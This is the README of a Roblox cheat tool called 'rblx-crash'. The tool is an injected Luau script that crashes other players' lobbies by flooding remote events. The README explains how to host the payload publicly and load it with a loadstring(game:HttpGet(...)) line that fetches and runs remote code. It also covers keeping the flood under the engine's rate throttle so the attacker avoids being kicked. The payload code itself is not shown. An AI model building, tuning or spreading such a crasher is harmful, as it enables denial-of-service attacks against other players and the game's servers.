# rblx-crash

Executor-side Luau. Two cross-client vectors — echo-remote relay flood + brute remote-queue sweep.
No chat, no Instances, no `_G` pollution. Rate-budgeted under the engine's `FireServer` throttle.

## Files
- `crash.lua` — payload, loadstring target.
- `loader.lua` — one-line loader.

## Publish (pick one)

### Gist — 15 seconds, no git
1. open gist.github.com
2. paste contents of `crash.lua` → Create **public** gist
3. hit **Raw** → copy the URL →
   `loadstring(game:HttpGet("<raw url>"))()`

### Repo — already git-initialised + committed here
1. create an empty **public** repo on github.com/new (name `rblx-crash`, no README)
2. in this folder:
   ```
   git remote add origin https://github.com/<YOU>/rblx-crash.git
   git push -u origin main
   ```
3. loader URL:
   `https://raw.githubusercontent.com/<YOU>/rblx-crash/main/crash.lua`

### gh CLI
```
winget install --id GitHub.cli
gh auth login
gh repo create rblx-crash --public --source . --push
```

## Run
Paste `loader.lua` into the executor inside a lobby/match.

## Tuning
- `CFG.rate` — total `FireServer` calls/s across workers. Engine throttle is ~500 req/s per client;
  default 260. Kicked before the lobby dies → `CFG.rate = 120`, raise `sweep_min`/`sweep_max`.
- `CFG.verbose` — console logs.
- kill mid-run: `getgenv().crasher_stop = true` — clear to rerun.
- `getconnections` missing in executor → echo probe skips, brute sweep still runs.
